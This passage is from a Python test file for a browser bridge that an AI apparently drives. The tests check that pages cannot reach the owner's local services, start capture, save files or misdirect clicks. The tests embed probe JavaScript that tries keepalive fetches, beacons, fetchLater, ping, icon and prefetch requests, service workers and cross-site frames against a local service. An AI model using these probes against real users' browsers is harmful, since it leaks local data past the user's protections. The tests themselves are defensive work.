    `worker-src 'none'`: the browser refuses the registration, nothing runs and no registration is left."""
    port4, _ = service
    operate(home, user_home, "host.browser.navigate", {"url": real_chrome, "snapshot": False})
    _Pages.worker_ticks.clear()
    registering = f"navigator.serviceWorker.register('/sw.js?svc={port4}').catch(() => null); 'started'"
    assert operate(home, user_home, "host.browser.evaluate", {"expression": registering, "snapshot": False})["ok"]
    time.sleep(3.0)
    assert _Pages.worker_ticks == []
    assert _Service.hits == []
    assert _registrations(home, user_home) == "0"
    assert hostchrome.close_all(home, {}, user_home) is True  # host off
    time.sleep(1.0)
    assert _Pages.worker_ticks == []
    assert [url for url in _workers(user_home) if HOST in url] == []


def test_the_owners_shared_worker_in_another_tab_keeps_working_in_the_real_chrome(
    home: Home, user_home: Path, real_chrome: str
) -> None:
    """Review 1 pass 4 of #1044 at ee5bd9b, defect D, in real headless Chromium: at ee5bd9b a SharedWorker of the
    owner's that started in another tab while an operation ran was closed for good (its page kept a dead port). Now the
    bridge closes no worker: the owner's worker - even of the bridge tab's own site - keeps beating after the
    operation."""
    origin = real_chrome.removesuffix("/start")
    operate(home, user_home, "host.browser.navigate", {"url": real_chrome, "snapshot": False})
    _Pages.owner_ticks.clear()
    port = _devtools_port(user_home)

    def owner_opens_a_tab() -> None:  # the owner, in another tab, while the operation runs
        httpx.put(f"http://127.0.0.1:{port}/json/new?{origin}/owner-page", timeout=5.0)

    opening = threading.Timer(0.3, owner_opens_a_tab)
    opening.start()
    try:
        waiting = "new Promise((resolve) => setTimeout(resolve, 2000))"
        operate(home, user_home, "host.browser.evaluate", {"expression": waiting, "snapshot": False})
    finally:
        opening.join()
    until = time.monotonic() + 5.0  # its first beat may come only after the operation on a busy machine
    while not _Pages.owner_ticks and time.monotonic() < until:
        time.sleep(0.05)
    assert _Pages.owner_ticks, "the owner's worker never beat"
    time.sleep(0.5)
    after = len(_Pages.owner_ticks)
    time.sleep(1.0)
    assert len(_Pages.owner_ticks) > after  # still beating after the operation


def test_a_cross_site_frame_of_the_real_tab_gets_the_checks(
    home: Home, user_home: Path, real_chrome: str, service: tuple[int, int]
) -> None:
    """Found with Review 1 pass 4 of #1044 (the reviewer's probe of frames): a frame of another site runs in a process
    of its own, whose requests the tab's own `Fetch` does not see - at ee5bd9b such a frame read the owner's local
    service. Now the frame is attached before it runs and gets the same checks: the service gets nothing."""
    port4, _ = service
    operate(home, user_home, "host.browser.navigate", {"url": real_chrome, "snapshot": False})
    _Pages.worker_ticks.clear()
    frame = json.dumps(real_chrome.replace(HOST, "other.test").replace("/start", f"/frame-probe?svc={port4}"))
    framing = (
        f"new Promise((resolve) => {{ const f = document.createElement('iframe'); f.src = {frame};"
        " f.onload = () => setTimeout(resolve, 1000); document.body.append(f); })"
    )
    operate(home, user_home, "host.browser.evaluate", {"expression": framing, "snapshot": False})
    # the frame ran (Chrome's own local-network check is off in this browser, Review 2 at 2eb6f0d, defect 4), and
    # only the bridge's checks of the frame's requests kept it from the service
    assert "/worker-tick/frame-ran" in _Pages.worker_ticks
    assert _Service.hits == []
    assert [path for path in _Pages.worker_ticks if "leak" in path] == []


def test_a_document_the_browser_fetched_from_this_computer_is_never_shown(
    home: Home, user_home: Path, chrome: FakeChrome, monkeypatch: pytest.MonkeyPatch
) -> None:
    """With documents read at their response (`NO_WORKERS`), the address the browser connected to comes from
    `Network.responseReceivedExtraInfo` (before the pause): a document of a name the browser resolved to this computer
    (`Loopback`) is failed, the operation ends and the tab is closed; an `EXEMPT` address and port is shown."""

    def fetched(request: str, url: str, space: str) -> list[Json]:
        extra = {
            "method": "Network.responseReceivedExtraInfo",
            "params": {"requestId": request, "resourceIPAddressSpace": space},
        }
        params = {
            "requestId": "F-" + request,
            "networkId": request,
            "request": {"url": url},
            "resourceType": "Document",
        }
        return [extra, {"method": "Fetch.requestPaused", "params": {**params, "responseStatusCode": 200}}]

    chrome.network = fetched("N1", "http://rebind.test/", "Loopback")
    assert refused(home, user_home, "host.browser.navigate", {"url": "http://rebind.test/"}) == "failed"
    assert {"requestId": "F-N1", "errorReason": "BlockedByClient"} in [
        call["params"] for call in chrome.calls if call["method"] == "Fetch.failRequest"
    ]
    assert not (home.path / hostchrome.TAB_FILE).exists()
    monkeypatch.setattr(hostchrome, "EXEMPT", frozenset({("127.0.0.1", 80)}))
    chrome.network = [
        *fetched("N2", "http://bridge.test/", "Loopback"),
        *fetched("N3", "http://example.com/", "Public"),
        *fetched("N4", "http://office.test/", "Local"),  # a host of a private network that is not this computer
    ]
    assert operate(home, user_home, "host.browser.navigate", {"url": "http://bridge.test/"})["ok"] is True
    fulfilled = [call["params"]["requestId"] for call in chrome.calls if call["method"] == "Fetch.fulfillRequest"]
    assert fulfilled == ["F-N2", "F-N3", "F-N4"]
    assert hostchrome.Browser.exempt(cast(Any, SimpleNamespace(resolved={})), "http://[::1") is False
    # Review 2 of #1044 at aab3c99, defect 3: from an address space other than `Public` although the system resolved
    # only public addresses (this computer's own address in its network): failed at its response, the tab closed
    for space, name in (("Local", "lan.test"), ("Private", "lan6.test")):
        chrome.calls.clear()
        chrome.network = fetched("N5", f"http://{name}/", space)
        assert refused(home, user_home, "host.browser.navigate", {"url": f"http://{name}/"}) == "failed", space
        assert {"requestId": "F-N5", "errorReason": "BlockedByClient"} in _sent(chrome, "Fetch.failRequest")
        assert not (home.path / hostchrome.TAB_FILE).exists()
    # `Unknown` - a response through a proxy (Review 2 of #1044 at a349734, defect 4) - is no finding here
    chrome.calls.clear()
    chrome.network = fetched("N6", "http://lan.test/", "Unknown")
    assert operate(home, user_home, "host.browser.navigate", {"url": "http://lan.test/"})["ok"] is True
    assert [call["requestId"] for call in _sent(chrome, "Fetch.fulfillRequest")] == ["F-N6"]


def test_which_documents_came_from_elsewhere_than_their_name_resolved_to(chrome: FakeChrome) -> None:
    """`Browser.elsewhere` and `public_address` (Review 2 of #1044 at aab3c99, defect 3)."""
    browser = hostchrome.Browser(chrome.url, time.monotonic() + 5)
    try:
        assert browser.elsewhere(None, "http://lan.test/") is False  # no space reported
        assert browser.elsewhere("Public", "http://lan.test/") is False
        assert browser.elsewhere("Loopback", "http://example.com/") is True
        assert browser.elsewhere("Local", "http://office.test/") is False
        assert browser.elsewhere("Local", "http://unknown.test/") is False  # failed at its request already
        assert browser.elsewhere("Local", "http://[::1") is True
    finally:
        browser.close()
    one = ".".join(["1"] * 4)
    assert hostchrome.public_address(one) is True
    assert hostchrome.public_address("::ffff:" + one) is True
    assert hostchrome.public_address(PRIVATE) is False
    assert hostchrome.public_address("not an address") is False
    assert hostchrome.public_address("127.0.0.1") is False


def test_a_document_past_the_bound_is_failed_and_never_runs_in_the_real_chrome(
    home: Home, user_home: Path, real_chrome: str
) -> None:
    """Review 1 pass 5 of #1044 at 0f275f9, defect E, in real headless Chromium: at 0f275f9 the bridge read a document's
    body as one answer; for a document of 34 MiB that answer passed `MAX_MESSAGE`, the connection ended, and the browser
    let the paused document run as it was - without the policy, unwatched. Now a document past `MAX_DOCUMENT` is
    failed - by its `Content-Length`, or while its stream is read - and its script never runs."""
    _Pages.ran.clear()
    for path in ("/large", "/large-stream"):
        found = operate(home, user_home, "host.browser.navigate", {"url": real_chrome.replace("/start", path)})
        assert found["ok"] is False, found
    time.sleep(1.0)
    assert _Pages.ran == []
    # the tab works on
    assert operate(home, user_home, "host.browser.navigate", {"url": real_chrome, "snapshot": False})["ok"] is True


def test_a_connection_lost_while_a_document_is_paused_leaves_nothing_running_in_the_real_chrome(
    home: Home, user_home: Path, real_chrome: str
) -> None:
    """Review 1 pass 5 of #1044 at 0f275f9, defect E, in real headless Chromium: the connection ends while a document
    is paused at its response (here forced the moment the browser reports it). At 0f275f9 the browser let the document
    run as it was and the bridge closed nothing: its timer ran on in the tab. Now the bridge connects again at once and
    closes its tab: nothing keeps running."""
    operate(home, user_home, "host.browser.navigate", {"url": real_chrome, "snapshot": False})
    target = str(json.loads((home.path / hostchrome.TAB_FILE).read_text())["target"])
    dropped: list[str] = []

    def dropping(url: str, **options: Any) -> Any:
        connection = open_blocking(url, **options)
        if dropped:  # the bridge's next connection works
            return connection
        receive = connection.recv

        def recv(*args: Any, **kwargs: Any) -> Any:
            raw = receive(*args, **kwargs)
            if not dropped and "/clock" in str(raw) and "responseStatusCode" in str(raw):
                dropped.append(str(raw))
                connection.close()
            return raw

        connection.recv = recv  # type: ignore[method-assign]
        return connection

    _Pages.ticks.clear()
    clock = real_chrome.replace("/start", "/clock")
    assert refused(home, user_home, "host.browser.navigate", {"url": clock}, opener=dropping) == "failed"
    assert dropped, "the document was never paused at its response"
    assert target not in _pages(user_home)
    assert not any("/clock" in url for url in _urls(user_home)), _urls(user_home)
    assert _stopped_ticking()
    assert not (home.path / hostchrome.TAB_FILE).exists()


def test_no_window_the_real_tab_opens_runs_anything(home: Home, user_home: Path, real_chrome: str) -> None:
    """Review 1 pass 5 of #1044 at 0f275f9, defect F, in real headless Chromium: at 0f275f9 a window the tab opened -
    a link or form with `target=_blank`, also `rel=noopener`, or `window.open`, also with `noopener` - loaded and ran
    its page outside the tab's checks and policy until the operation closed it. Now each is closed before its first
    request: its page is never even asked for, nothing runs and no registration is left."""
    windows = real_chrome.replace("/start", "/windows")
    for line in (
        '- link "Blank link"',
        '- link "Noopener link"',
        '- button "Open"',
        '- button "Open noopener"',
        '- button "Send"',
    ):
        page = operate(home, user_home, "host.browser.navigate", {"url": windows})
        _Pages.opened.clear()
        assert operate(home, user_home, "host.browser.click", {"target": _ref(page["snapshot"], line)})["ok"] is True
        time.sleep(0.5)
        assert _Pages.opened == [], (line, _Pages.opened)
        assert not any("/opened" in url for url in _urls(user_home)), (line, _urls(user_home))
    assert _registrations(home, user_home) == "0"


def _nothing_leaked(*, loaded: bool = False) -> None:
    """After `LATE_SECONDS` and more: the late cross-site page's workers never ran and the service got nothing; the page
    itself never ran either, unless it was `loaded` under the checks by an operation (its own request only)."""
    time.sleep(LATE_SECONDS + 2.0)
    ran = [path for path in _Pages.worker_ticks if not (loaded and path == "/worker-tick/leaky-ran")]
    assert ran == [], _Pages.worker_ticks
    assert _Service.hits == [], _Service.hits


def test_a_navigation_started_by_the_bridges_own_read_of_the_page_never_commits_after_it_in_the_real_chrome(
    home: Home, user_home: Path, real_chrome: str, service: tuple[int, int]
) -> None:
    """Review 2 of #1044 at 2eb6f0d, defect 1, in real headless Chromium: a getter on `document.title` - which the
    bridge reads at the end of every operation (`PAGE_JS`) - sends the tab to a cross-site page that answers late. At
    2eb6f0d that navigation was let through, its response arrived after the bridge had let go, the page committed
    without `worker-src 'none'` and its workers read the owner's local service. Now the end of the operation fails it
    (or closes the tab): nothing of it runs."""
    port4, _ = service
    _Pages.worker_ticks.clear()
    getter = real_chrome.replace("/start", f"/getter?svc={port4}")
    assert operate(home, user_home, "host.browser.navigate", {"url": getter, "snapshot": False})["title"] == "getter"
    _nothing_leaked()


def test_a_late_navigation_of_a_frame_never_commits_after_the_operation_in_the_real_chrome(
    home: Home, user_home: Path, real_chrome: str, service: tuple[int, int]
) -> None:
    """Review 2 of #1044 at 2eb6f0d, defect 1, the plain case without a getter: a page's cross-site frame (`src`, a
    plain navigation) answers `LATE_SECONDS` late, and the `navigate` waits only for `domcontentloaded` - the frame's
    navigation is in flight when the operation ends, deterministically. (A `location.href` of the main frame set before
    the bridge's last read of the page commits during the operation, under the checks - that read waits for it; one
    set later by the page's own timer is held by the freeze, whose message Chrome handles before the page's timers.)"""
    port4, _ = service
    _Pages.worker_ticks.clear()
    framing = real_chrome.replace("/start", f"/framing?svc={port4}")
    navigate = {"url": framing, "snapshot": False, "wait_until": "domcontentloaded"}
    assert operate(home, user_home, "host.browser.navigate", navigate)["title"] == "framing"
    _nothing_leaked()
    # the next operation: at 2eb6f0d it woke the page, whose frame had committed without the policy while the tab was
    # frozen, and its workers started; here it opens the page again under the checks - the frame's own request may
    # run then, its workers never
    operate(home, user_home, "host.browser.snapshot", {})
    _nothing_leaked(loaded=True)
    # the tab still serves the next operation (or a new one was opened)
    assert operate(home, user_home, "host.browser.navigate", {"url": real_chrome, "snapshot": False})["ok"] is True


def test_no_camera_microphone_or_screen_capture_starts_in_the_real_chrome(
    home: Home, user_home: Path, real_chrome: str
) -> None:
    """Review 2 of #1044 at 2eb6f0d, defect 2, in real headless Chromium with a fake camera and microphone that grant
    without asking: at 2eb6f0d `getUserMedia` and `getDisplayMedia` from `evaluate` got streams (which a peer
    connection kept sending while the tab was frozen). Now the browser refuses every capture in the tab
    (`NO_CAPTURE`)."""
    operate(home, user_home, "host.browser.navigate", {"url": real_chrome, "snapshot": False})
    capturing = (
        "const media = navigator.mediaDevices; const said = (e) => e.name;"
        " Promise.all([media.getUserMedia({video: true, audio: true}).then(() => 'granted', said),"
        " media.getDisplayMedia ? media.getDisplayMedia({video: true}).then(() => 'granted', said) : 'none'])"
    )
    found = operate(home, user_home, "host.browser.evaluate", {"expression": capturing, "snapshot": False})
    assert "granted" not in found["value"], found["value"]


def test_the_peer_connections_of_the_page_are_closed_at_the_end_of_an_operation_in_the_real_chrome(
    home: Home, user_home: Path, real_chrome: str
) -> None:
    """Review 2 of #1044 at 2eb6f0d, defect 2: a peer connection the page made (here two, one with a data channel) is
    closed at the end of the operation (`PEERS_JS`, `CLOSE_PEERS_JS`; at 2eb6f0d they were still `stable,stable` in
    the next operation), and since Review 1 pass 9 (defect I) the page itself is gone between operations: the next
    operation finds a fresh page without them."""
    operate(home, user_home, "host.browser.navigate", {"url": real_chrome, "snapshot": False})
    peers = "window.peers = [new RTCPeerConnection(), new RTCPeerConnection()]; peers[0].createDataChannel('x'); 1"
    assert operate(home, user_home, "host.browser.evaluate", {"expression": peers, "snapshot": False})["ok"] is True
    states = "window.peers ? window.peers.map((peer) => peer.signalingState).join(',') : 'gone'"
    found = operate(home, user_home, "host.browser.evaluate", {"expression": states, "snapshot": False})
    assert found["value"] in ('"closed,closed"', '"gone"')


def test_the_real_tab_never_saves_a_file(home: Home, user_home: Path, real_chrome: str) -> None:
    """Review 2 of #1044 at 2eb6f0d, defect 3, in real headless Chromium: at 2eb6f0d a `navigate` to an attachment
    saved it into `~/Downloads`, outside the gate of `host.file`. Now an attachment or a body the browser would not
    show is failed at its response, and a download the page starts (`a[download]` of a `blob:`) is cancelled: no file
    appears."""
    downloads = user_home / "Downloads"
    for path in ("/attachment", "/binary"):
        found = operate(home, user_home, "host.browser.navigate", {"url": real_chrome.replace("/start", path)})
        assert found["ok"] is False, found
    operate(home, user_home, "host.browser.navigate", {"url": real_chrome, "snapshot": False})
    saving = (
        "const link = document.createElement('a'); link.download = 'blob.txt';"
        f" link.href = URL.createObjectURL(new Blob([{json.dumps(DOWNLOAD_BODY.decode())}]));"
        " document.body.append(link); link.click(); new Promise((resolve) => setTimeout(resolve, 1000))"
    )
    operate(home, user_home, "host.browser.evaluate", {"expression": saving, "snapshot": False})
    time.sleep(1.5)
    saved = [
        str(path)
        for path in user_home.rglob("*")
        if path.is_file() and "Library" not in path.parts and DOWNLOAD_BODY in path.read_bytes()
    ]
    assert saved == [], saved
    assert not downloads.exists() or list(downloads.iterdir()) == []


def test_a_ref_of_a_page_that_reads_otherwise_after_its_reopen_is_never_clicked_in_the_real_chrome(
    home: Home, user_home: Path, real_chrome: str
) -> None:
    """Review 1 pass 10 of #1044 at 1c9bab3, defect J, in real headless Chromium: a list whose order changes between
    loads. At 1c9bab3 the ref of "Keep" from the last snapshot was clicked on the reopened page and hit "Delete" with
    `ok: true`. Now the click after the reopen is refused (the page does not read as the session saw it) and its
    answer carries the reopened page; a click on a ref of that snapshot hits the right element."""
    _Pages.orders.clear()
    _Pages.chosen.clear()
    page = operate(home, user_home, "host.browser.navigate", {"url": real_chrome.replace("/start", "/order")})
    refused = operate(home, user_home, "host.browser.click", {"target": _ref(page["snapshot"], '- button "Keep"')})
    assert (refused["ok"], refused["error"]) == (False, hostchrome.REOPENED)
    time.sleep(0.5)
    assert _Pages.chosen == []
    clicked = operate(home, user_home, "host.browser.click", {"target": _ref(refused["snapshot"], '- button "Keep"')})
    assert clicked["ok"] is True
    time.sleep(0.5)
    assert _Pages.chosen == ["/chosen?keep"]


def test_a_form_whose_typed_text_is_gone_with_the_reopen_is_never_sent_in_the_real_chrome(
    home: Home, user_home: Path, real_chrome: str
) -> None:
    """Review 1 pass 10 of #1044 at 1c9bab3, defect J, in real headless Chromium: a transfer form prefilled with 1000;
    the session typed 10, then clicked "Transfer" in the next operation. At 1c9bab3 the reopen had reset the field and
    the site received `amount=1000` with `ok: true`. Now the click is refused and nothing reaches the site."""
    _Pages.chosen.clear()
    page = operate(home, user_home, "host.browser.navigate", {"url": real_chrome.replace("/start", "/transfer")})
    typed = operate(
        home, user_home, "host.browser.type", {"target": _ref(page["snapshot"], '- textbox "Amount"'), "text": "10"}
    )
    assert '[value="10"]' in typed["snapshot"]
    sent = operate(home, user_home, "host.browser.click", {"target": _ref(typed["snapshot"], '- button "Transfer"')})
    assert (sent["ok"], sent["error"]) == (False, hostchrome.REOPENED)
    assert '[value="1000"]' in sent["snapshot"]
    time.sleep(0.5)
    assert _Pages.chosen == []


def test_two_links_that_read_alike_are_never_mixed_up_after_a_reopen_in_the_real_chrome(
    home: Home, user_home: Path, real_chrome: str
) -> None:
    """Review 1 pass 11 of #1044 at 9017e52, defect K, in real headless Chromium: two links both named "Open", to
    `/act?what=view` and `/act?what=delete`, that swap places on every load - the snapshot reads the same. The session
    reads their addresses with `evaluate` and clicks the ref of "view" in the next operation. At 9017e52 the identical
    snapshot let the click through and it opened "delete". Now the element behind the ref has another fingerprint
    (its `href`, its place): the click is refused - it opens the one the session read, or nothing, never the other."""
    _Pages.loads.clear()
    _Pages.chosen.clear()
    links = real_chrome.replace("/start", "/links")
    operate(home, user_home, "host.browser.navigate", {"url": links, "snapshot": False})
    for _ in range(4):
        reading = "Array.from(document.querySelectorAll('a')).map((a) => new URL(a.href).search)"
        read = operate(home, user_home, "host.browser.evaluate", {"expression": reading})
        view = "e1" if json.loads(read["value"])[0] == "?what=view" else "e2"
        clicked = operate(home, user_home, "host.browser.click", {"target": view})
        assert clicked["ok"] is False or clicked["url"].endswith("?what=view"), clicked
        if clicked["ok"] is False:
            assert clicked["error"] == hostchrome.REOPENED
    time.sleep(0.5)
    assert "/act?what=delete" not in _Pages.chosen, _Pages.chosen


def test_two_icon_buttons_with_swapped_actions_are_never_mixed_up_after_a_reopen_in_the_real_chrome(
    home: Home, user_home: Path, real_chrome: str
) -> None:
    """Review 1 pass 11 of #1044 at 9017e52, defect K: two icon-only buttons (no name: `- button ""` each) whose actions
    swap places on every load. At 9017e52 the click on the ref of the first one ran the other's action. Now the
    fingerprint (the button's `onclick` and its icon's `src`) differs: refused, no action runs."""
    _Pages.loads.clear()
    _Pages.chosen.clear()
    page = operate(home, user_home, "host.browser.navigate", {"url": real_chrome.replace("/start", "/icons")})
    assert page["snapshot"].count('- button ""') == 2
    clicked = operate(home, user_home, "host.browser.click", {"target": "e1"})
    assert (clicked["ok"], clicked["error"]) == (False, hostchrome.REOPENED)
    time.sleep(0.5)
    assert _Pages.chosen == []


def test_a_selector_to_an_element_outside_the_snapshot_is_refused_after_a_reopen_in_the_real_chrome(
    home: Home, user_home: Path, real_chrome: str
) -> None:
    """Review 1 pass 11 of #1044 at 9017e52, defect K: a CSS selector that names an element the snapshot holds no ref
    of (a `div` with a handler). At 9017e52 the click after the reopen went through and ran its handler. Now a
    selector after a reopen acts only on an element whose fingerprint the session saw: refused."""
    _Pages.chosen.clear()
    page = operate(home, user_home, "host.browser.navigate", {"url": real_chrome.replace("/start", "/secret")})
    assert '- button "Go"' in page["snapshot"]
    clicked = operate(home, user_home, "host.browser.click", {"target": "#secret"})
    assert (clicked["ok"], clicked["error"]) == (False, hostchrome.REOPENED)
    time.sleep(0.5)
    assert _Pages.chosen == []
    # a selector of an element the session saw goes on
    assert operate(home, user_home, "host.browser.click", {"target": "button"})["ok"] is True


@pytest.mark.parametrize("path", ["/forms", "/items"])
def test_what_decides_an_action_beside_its_element_is_part_of_the_page_seen_in_the_real_chrome(
    home: Home, user_home: Path, real_chrome: str, path: str
) -> None:
    """Review 1 pass 12 of #1044 at 7933110, defect L, in real headless Chromium: two "Remove" buttons alike, whose
    action is decided beside them - by a hidden field of each one's form (`/forms`, no script) or by the data of each
    one's list item read by one listener of the list (`/items`) - swap places on every load. At 7933110 the button's
    own fingerprint was the same and the click on the ref of the first one sent the other's choice. Now the whole
    page (its markup and form state) must be the one the session saw: refused, nothing reaches the site."""
    _Pages.loads.clear()
    _Pages.chosen.clear()
    page = operate(home, user_home, "host.browser.navigate", {"url": real_chrome.replace("/start", path)})
    assert page["snapshot"].count('- button "Remove"') == 2
    for _ in range(3):
        clicked = operate(home, user_home, "host.browser.click", {"target": "e1"})
        assert (clicked["ok"], clicked["error"]) == (False, hostchrome.REOPENED)
    time.sleep(0.5)
    assert _Pages.chosen == []


def test_a_layer_over_the_target_takes_no_click_of_the_bridge_in_the_real_chrome(
    home: Home, user_home: Path, real_chrome: str
) -> None:
    """Review 1 pass 12 of #1044 at 7933110, in real headless Chromium: a transparent layer over the whole page takes
    every click. At 7933110 the click on the ref of "Go" reached the layer's handler. Now the bridge looks, in its own
    world, which element is at the click's point: another one refuses the click (`COVERED`)."""
    _Pages.chosen.clear()
    page = operate(home, user_home, "host.browser.navigate", {"url": real_chrome.replace("/start", "/overlay")})
    clicked = operate(home, user_home, "host.browser.click", {"target": _ref(page["snapshot"], '- button "Go"')})
    assert (clicked["ok"], clicked["error"]) == (False, hostchrome.COVERED)
    time.sleep(0.5)
    assert _Pages.chosen == []


@pytest.mark.parametrize("kind", ["real_chrome", "windowed_chrome"])
@pytest.mark.parametrize("path", ["/shift", "/banner", "/pointer", "/hover"])
def test_a_page_that_moves_after_the_bridge_looked_never_gets_the_click_elsewhere_in_the_real_chrome(
    home: Home, user_home: Path, request: pytest.FixtureRequest, path: str, kind: str
) -> None:
    """Review 1 pass 13 of #1044 at 251ca05, defect N, in real headless Chromium: the layout changes after the bridge
    looked - a placeholder above "Keep" and "Delete" removed 300 ms after the load (`/shift`) or as the pointer arrives
    (`/pointer`), a banner inserted above them after 300 ms (`/banner`), a layer over "Keep" that appears only while
    it is hovered (`/hover`). At 251ca05 the press went to the old point and reached "Delete" or the banner. Now the
    target must hold still, the point, the element there and the page are read again with the pointer on it, and the
    press is guarded: the click is refused, or it reaches "Keep" - never another element. The same in a windowed
    Chromium (Review 1 pass 17 at 8dea77d, defect P)."""
    real_chrome = str(request.getfixturevalue(kind))
    _Pages.chosen.clear()
    page = operate(home, user_home, "host.browser.navigate", {"url": real_chrome.replace("/start", path)})
    clicked = operate(home, user_home, "host.browser.click", {"target": _ref(page["snapshot"], '- button "Keep"')})
    time.sleep(0.8)
    if clicked["ok"] is False:
        assert clicked["error"] in (hostchrome.COVERED, hostchrome.MOVING, hostchrome.REOPENED), clicked
        assert _Pages.chosen == []
    else:
        assert _Pages.chosen == ["/act?what=keep"]


def test_a_click_and_an_enter_reach_the_page_in_a_windowed_chrome(
    home: Home, user_home: Path, windowed_chrome: str
) -> None:
    """Review 1 pass 17 of #1044 at 8dea77d, defect P, in a windowed Chromium on a virtual display: at 8dea77d the
    bridge's tab was a background tab of the window that shows another tab, and the browser delivered no input to it -
    a click answered `ok` and the site got nothing, a typed text with `submit` arrived but its form was never sent. Now
    the tab is a window of its own, not brought to the front: the click and the Enter reach the page."""
    _Pages.chosen.clear()
    page = operate(home, user_home, "host.browser.navigate", {"url": windowed_chrome.replace("/start", "/windowed")})
    clicked = operate(home, user_home, "host.browser.click", {"target": _ref(page["snapshot"], '- button "Keep"')})
    time.sleep(0.5)
    assert (clicked["ok"], _Pages.chosen) == (True, ["/act?what=keep"]), clicked
    query = _ref(clicked["snapshot"], '- textbox "Query"')
    typed = operate(home, user_home, "host.browser.type", {"target": query, "text": "hello", "submit": True})
    time.sleep(0.5)
    assert (typed["ok"], _Pages.chosen) == (True, ["/act?what=keep", "/sent?q=hello"]), typed


def test_input_the_browser_does_not_deliver_is_never_answered_ok_in_a_windowed_chrome(
    home: Home, user_home: Path, windowed_chrome: str, monkeypatch: pytest.MonkeyPatch
) -> None:
    """Review 1 pass 17 of #1044 at 8dea77d, defect P: where the browser delivers no input to the bridge's tab (here
    forced as at 8dea77d: a background tab of the window that shows another tab, without the focus emulation that
    shows it), a click and a typed `submit` are refused - `UNDELIVERED`, `UNREACHED` -, never answered `ok`, and
    nothing reaches the site."""
    monkeypatch.setattr(hostchrome, "NEW_TAB", {"url": hostchrome.BLANK, "background": True}, raising=False)
    monkeypatch.setattr(hostchrome, "SHOWN", {"enabled": False}, raising=False)
    _Pages.chosen.clear()
    page = operate(home, user_home, "host.browser.navigate", {"url": windowed_chrome.replace("/start", "/windowed")})
    clicked = operate(home, user_home, "host.browser.click", {"target": _ref(page["snapshot"], '- button "Keep"')})
    assert (clicked["ok"], clicked.get("error")) == (False, getattr(hostchrome, "UNDELIVERED", "undelivered")), clicked
    query = _ref(clicked["snapshot"], '- textbox "Query"')
    typed = operate(home, user_home, "host.browser.type", {"target": query, "text": "hello", "submit": True})
    assert (typed["ok"], typed.get("error")) == (False, getattr(hostchrome, "UNREACHED", "unreached")), typed
    time.sleep(0.5)
    assert _Pages.chosen == []


@pytest.mark.parametrize("field", ["Story", "Note"])
def test_an_enter_that_adds_a_line_is_ok_in_a_windowed_chrome(
    home: Home, user_home: Path, windowed_chrome: str, field: str
) -> None:
    """Review 1 pass 18 of #1044 at 07e8a55, defect Q, in a windowed Chromium: an Enter in a `<textarea>` (`Story`) or a
    contenteditable element (`Note`) of a form with a submit button adds a line - the browser sends no form. At 07e8a55
    the bridge took every form with a submit button for one an Enter sends, and answered the delivered Enter `ok:
    false` (`the Enter did not reach the page or the form was not sent`). Now only a text-like `<input>` sends its form
    by an Enter: the Enter arrived (the page counts its input), the answer is `ok`, nothing was sent."""
    _Pages.chosen.clear()
    page = operate(home, user_home, "host.browser.navigate", {"url": windowed_chrome.replace("/start", "/editors")})
    typing = {"target": _ref(page["snapshot"], f'- textbox "{field}"'), "text": "hello", "submit": True}
    typed = operate(home, user_home, "host.browser.type", typing)
    assert (typed["ok"], typed.get("error"), typed["title"]) == (True, None, f"{field} 6"), typed
    time.sleep(0.5)
    assert _Pages.chosen == []


def test_no_picture_in_picture_window_opens_in_the_real_chrome(home: Home, user_home: Path, real_chrome: str) -> None:
    """Review 1 pass 17 of #1044 at 8dea77d: `documentPictureInPicture.requestWindow` opens a window without
    `window.open`; `REFUSE_JS` rejects it."""
    operate(home, user_home, "host.browser.navigate", {"url": real_chrome, "snapshot": False})
    asking = (
        "window.documentPictureInPicture ? documentPictureInPicture.requestWindow()"
        ".then(() => 'opened', (error) => String(error.message)) : 'none'"
    )
    found = operate(home, user_home, "host.browser.evaluate", {"expression": asking, "snapshot": False})
    assert json.loads(found["value"]) in ("a picture-in-picture window is refused in the bridge's tab", "none"), found


@pytest.mark.parametrize("text", ["", "abc", "x" * 55, "y" * 56, "z" * 64, "Grüße, 東京 " * 40])
def test_the_fingerprint_is_sha_256_in_the_real_chrome(
    home: Home, user_home: Path, real_chrome: str, text: str
) -> None:
    """The fingerprint's hash, as the bridge runs it in the page (`PRINT_JS`), is SHA-256 of the text's UTF-8 - also
    across the length of one block and with characters beyond ASCII."""
    operate(home, user_home, "host.browser.navigate", {"url": real_chrome, "snapshot": False})
    expression = f"(() => {{ {hostchrome.PRINT_JS} return sha256({json.dumps(text)}); }})()"
    found = operate(home, user_home, "host.browser.evaluate", {"expression": expression, "snapshot": False})
    assert json.loads(found["value"]) == hashlib.sha256(text.encode()).hexdigest()


KEEPALIVE_JS = """(() => {
  const url = %s, said = [];
  const tried = (name, send) => { try { said.push(name + ' ' + String(send())); }
    catch (error) { said.push(name + ' refused'); } };
  const kept = {keepalive: true, mode: 'no-cors'};
  tried('fetch', () => { fetch(url, kept).catch(() => null); return 'called'; });
  tried('request', () => { fetch(new Request(url, kept)).catch(() => null); return 'called'; });
  tried('beacon', () => navigator.sendBeacon(url, 'x'));
  tried('later', () => typeof fetchLater === 'function' ? (fetchLater(url, {activateAfter: 0}), 'called') : 'none');
  const frame = document.createElement('iframe'); document.body.append(frame);
  tried('frame beacon', () => frame.contentWindow.navigator.sendBeacon(url, 'x'));
  tried('frame fetch', () => { frame.contentWindow.fetch(url, kept).catch(() => null); return 'called'; });
  tried('icon', () => { const icon = document.createElement('link'); icon.rel = 'icon'; icon.href = url;
    document.head.append(icon); return 'added'; });
  tried('prefetch', () => { const next = document.createElement('link'); next.rel = 'prefetch'; next.href = url + '&p';
    document.head.append(next); return 'added'; });
  return said;
})()"""
"""Every way of a page to send a request that is kept alive beyond the page (Review 2 of #1044 at aab3c99, defect 1),
also from an empty frame of its own."""
PING_JS = """(() => { const link = document.createElement('a'); link.href = location.href.split('?')[0] + '?pinged';
  link.ping = %s; document.body.append(link); link.click(); return 'clicked'; })()"""
"""A hyperlink's `ping`, which the browser sends kept alive as the link is followed."""


def test_no_request_kept_alive_beyond_the_page_reaches_this_computer_in_the_real_chrome(
    home: Home, user_home: Path, real_chrome: str, service: tuple[int, int], monkeypatch: pytest.MonkeyPatch
) -> None:
    """Review 2 of #1044 at aab3c99, defect 1, in real headless Chromium: a `fetch` with `keepalive`, a beacon,
    `fetchLater` (also from an empty frame of the page), a hyperlink's `ping`, the page's icon and a prefetch, to an
    allowed server that answers after the operation with a redirect to the owner's local service. At aab3c99 the bridge
    let them through, let go at the end of the operation, and the browser followed the redirect unchecked: the service
    was reached. Now the page cannot send them (`REFUSE_JS`), the browser's own `ping`, icon and prefetch are failed at
    their request (`REFUSED_TYPES`), and the end of the operation waits for every request it let through: nothing
